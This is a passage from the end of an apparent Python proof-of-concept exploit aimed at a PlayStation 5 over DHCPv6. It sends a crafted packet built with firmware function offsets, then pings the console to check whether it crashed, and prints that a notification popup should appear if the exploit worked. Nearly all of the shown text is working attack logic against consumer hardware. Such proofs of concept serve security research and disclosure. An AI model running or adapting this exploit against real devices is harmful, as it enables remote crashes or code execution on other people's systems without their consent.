               f'dispatcher=N+0x{fw["dispatcher"]:x}, '
               f'sendnotif=N+0x{fw["sendnotif"]:x}')
        send_pkt(sock, pkt, src, ifidx)
        print(f'[*] Exploit sent ({len(pkt)} bytes)')

        wait_msg(sock, [DHCP6_REQUEST], timeout=3)

        print('[*] Checking system stability...')
        ping_target = f'{src.split("%")[0]}%{_ifname}'
        time.sleep(2)
        alive = ping_alive(ping_target)
        print(f'[*] System {"ALIVE" if alive else "DEAD"} at +2s')

        if alive:
            for t in [5, 10]:
                time.sleep(3)
                a = ping_alive(ping_target, timeout=1)
                print(f'[*] System {"ALIVE" if a else "DEAD"} at +{t}s')
                if not a:
                    break

            print('\n' + '=' * 64)
            print(f'  Notification message sent: "{args.message}"')
            print('  Check the PS5 screen for the popup notification.')
            print('=' * 64)
        else:
            print('[-] System crashed — exploit may have failed')
            vprint(f'  [DBG] Exploit packet was {len(pkt)}B, '
                   f'DS_OFF=0x{DS_OFF:x}')

        break

    sock.close()
    return 0


if __name__ == '__main__':
    sys.exit(main())
